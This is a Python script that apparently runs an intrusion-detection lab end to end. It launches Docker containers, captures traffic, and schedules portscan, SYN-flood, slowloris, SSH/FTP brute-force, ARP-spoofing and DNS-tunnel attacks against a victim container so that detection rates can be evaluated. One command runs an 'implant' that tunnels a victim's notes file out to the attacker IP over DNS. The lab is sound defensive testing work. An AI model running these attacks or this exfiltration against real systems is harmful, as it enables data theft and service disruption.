"""
Run the Sentinel network lab end to end.

  1. build and start the containers (docker compose)
  2. check the sensor really sees client<->victim unicast (hub mode works)
  3. start a whole-run capture on the sensor
  4. benign traffic for a baseline period, then each attack in turn while
     benign traffic keeps running in the background
  5. stop the capture, convert it with CICFlowMeter inside the sensor
  6. evaluate (eval/lab_eval.py): per-attack detection rate and false positives

Every timestamp comes from the containers' clock (the same kernel that stamps
the pcap), not the Windows host clock.

  python lab/run_lab.py                 # full run, ~11 minutes
  python lab/run_lab.py --quick         # shorter attacks and gaps, ~5 minutes
  python lab/run_lab.py --no-build --only portscan,synflood
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import threading
import time

LAB = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(LAB)
COMPOSE = ["docker", "compose", "-f", os.path.join(LAB, "docker-compose.yml")]

HOSTS = {"victim": "172.28.0.10", "client": "172.28.0.20", "attacker": "172.28.0.66", "sensor": "172.28.0.5"}

# name, container, command, pause benign traffic while it runs?
ATTACKS = [
    ("portscan", "attacker", "/lab/attacks/portscan.sh", False),
    ("synflood", "attacker", "/lab/attacks/synflood.sh", False),
    ("slowloris", "attacker", "/lab/attacks/slowloris.sh", False),
    ("ssh_bruteforce", "attacker", "/lab/attacks/ssh_brute.sh", False),
    ("ftp_bruteforce", "attacker", "/lab/attacks/ftp_brute.sh", False),
    ("dns_tunnel", "victim",
     "python3 /opt/implant/dns_tunnel_client.py --server 172.28.0.66 --file /home/admin/notes.txt", False),
    # Benign traffic pauses during ARP poisoning: with the client's and victim's
    # caches poisoned and no forwarding, their sessions break, and broken
    # sessions are an effect of the attack, not benign behaviour.
    ("arp_spoof", "attacker", "/lab/attacks/arp_spoof.sh", True),
]


def log(msg: str) -> None:
    print(f"[lab {time.strftime('%H:%M:%S')}] {msg}", flush=True)


def dc(*args: str, check: bool = True, capture: bool = False, timeout: float | None = None):
    res = subprocess.run(COMPOSE + list(args), cwd=LAB, text=True, timeout=timeout,
                         capture_output=capture)
    if check and res.returncode != 0:
        raise SystemExit(f"docker compose {' '.join(args)} failed ({res.returncode}):\n"
                         f"{(res.stdout or '')[-2000:]}{(res.stderr or '')[-2000:]}")
    return res


def sh(service: str, cmd: str, env: dict | None = None, detach: bool = False, check: bool = True,
       timeout: float | None = None) -> str:
    args = ["exec", "-T"] + (["-d"] if detach else [])
    for k, v in (env or {}).items():
        args += ["-e", f"{k}={v}"]
    res = dc(*args, service, "sh", "-c", cmd, check=check, capture=True, timeout=timeout)
    return (res.stdout or "") + (res.stderr or "")


def container_now() -> float:
    return float(sh("sensor", "date +%s.%N").strip())


def wait_for_victim(timeout: float = 90) -> None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        tcp = sh("victim", "ss -ltn", check=False)
        udp = sh("victim", "ss -lun", check=False)
        if all(f":{p} " in tcp for p in (21, 22, 80)) and ":53 " in udp:
            log("victim services up: ftp, ssh, http, dns")
            return
        time.sleep(2)
    raise SystemExit("victim services did not come up:\n" + tcp + udp)


def check_hub_mode() -> int:
    """Ping client->victim and count how many of those packets the sensor captured."""
    filt = f"icmp and host {HOSTS['client']} and host {HOSTS['victim']}"
    cmd = f"timeout 10 tcpdump -i $(cat /run/sensor_iface) -n -c 6 '{filt}' 2>/dev/null | wc -l"
    out: dict = {}
    t = threading.Thread(target=lambda: out.setdefault("n", sh("sensor", cmd, check=False)))
    t.start()
    time.sleep(2)
    sh("client", f"ping -c 3 -i 0.3 {HOSTS['victim']}", check=False)
    t.join()
    try:
        return int(out.get("n", "0").strip().splitlines()[-1])
    except (ValueError, IndexError):
        return 0


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--no-build", action="store_true")
    ap.add_argument("--quick", action="store_true", help="shorter run (for a smoke test)")
    ap.add_argument("--only", default="", help="comma-separated attack names")
    ap.add_argument("--run-id", default=time.strftime("%Y%m%d-%H%M%S"))
    ap.add_argument("--keep-up", action="store_true", help="leave the containers running afterwards")
    args = ap.parse_args()

    baseline, gap, tail = (30, 8, 15) if args.quick else (90, 15, 30)
    env = {"SYN_COUNT": "10000", "SLOW_SECONDS": "25", "BRUTE_SECONDS": "30", "ARP_SECONDS": "15"} if args.quick else {}
    plan = [a for a in ATTACKS if not args.only or a[0] in args.only.split(",")]

    run_dir = os.path.join(LAB, "runs", args.run_id)
    os.makedirs(run_dir, exist_ok=True)
    rel = f"/runs/{args.run_id}"

    log("starting containers" + ("" if args.no_build else " (building images; first build takes a few minutes)"))
    dc("up", "-d", *([] if args.no_build else ["--build"]))
    print(dc("logs", "hubmode", capture=True).stdout.strip())
    wait_for_victim()
    time.sleep(3)  # sensor writes /run/sensor_iface on start
    seen = check_hub_mode()
    log(f"hub-mode check: sensor captured {seen}/6 client<->victim ICMP packets")
    if seen < 6:
        raise SystemExit("The sensor cannot see unicast between other containers, so the bridge is not in "
                         "hub mode. Check `docker compose -f lab/docker-compose.yml logs hubmode`.")

    macs = {name: sh(name, "cat /sys/class/net/eth0/address").strip().lower()
            for name in ("victim", "client", "attacker")}
    meta = {"run_id": args.run_id, "hosts": HOSTS, "macs": macs, "quick": args.quick,
            "attacks": [a[0] for a in plan], "baseline_seconds": baseline, "gap_seconds": gap}

    log(sh("sensor", f"capture.sh start {rel}/capture.pcap").strip())
    meta["capture_start"] = container_now()
    sh("client", "rm -f /tmp/benign.pause")
    log(f"benign traffic on; baseline {baseline}s")
    time.sleep(baseline)

    schedule = []
    for name, service, cmd, pause in plan:
        if pause:
            sh("client", "touch /tmp/benign.pause")
            time.sleep(3)
        evidence: dict = {}
        if name == "arp_spoof":
            def watch_cache() -> None:
                time.sleep(6)
                evidence["victim_neigh_client"] = sh("victim", f"ip neigh show {HOSTS['client']}", check=False).strip()
                evidence["client_neigh_victim"] = sh("client", f"ip neigh show {HOSTS['victim']}", check=False).strip()
            watcher = threading.Thread(target=watch_cache)
            watcher.start()
        log(f"attack: {name}")
        start = container_now()
        output = sh(service, cmd, env={**env, "VICTIM": HOSTS["victim"], "CLIENT": HOSTS["client"]},
                    check=False, timeout=900)
        end = container_now()
        if name == "arp_spoof":
            watcher.join()
            evidence["victim_cache_poisoned"] = macs["attacker"] in evidence.get("victim_neigh_client", "").lower()
        schedule.append({"name": name, "host": service, "command": cmd, "start": start, "end": end,
                         "seconds": round(end - start, 1), "output_tail": output[-1500:], **evidence})
        log(f"  {name} took {end - start:.0f}s")
        if pause:
            sh("client", "rm -f /tmp/benign.pause")
        time.sleep(gap)

    time.sleep(tail)
    sh("client", "touch /tmp/benign.pause")
    time.sleep(3)
    meta["capture_end"] = container_now()
    log(sh("sensor", "capture.sh stop").strip()[-300:])

    with open(os.path.join(run_dir, "meta.json"), "w", encoding="utf-8") as fh:
        json.dump(meta, fh, indent=2)
    with open(os.path.join(run_dir, "schedule.json"), "w", encoding="utf-8") as fh:
        json.dump(schedule, fh, indent=2)

    log("converting the whole-run capture with CICFlowMeter")
    log(sh("sensor", f"cfm {rel}/capture.pcap {rel}/", timeout=1800).strip()[-400:])
    log("running the ARP/DNS packet rules over the capture")
    log(sh("sensor", f"python3 /opt/sensor/rules.py {rel}/capture.pcap {rel}/rules.jsonl", timeout=1800).strip())

    if not args.keep_up:
        dc("stop")
    log(f"evaluating {run_dir}")
    subprocess.run([sys.executable, os.path.join(ROOT, "eval", "lab_eval.py"), run_dir], check=True)


if __name__ == "__main__":
    main()
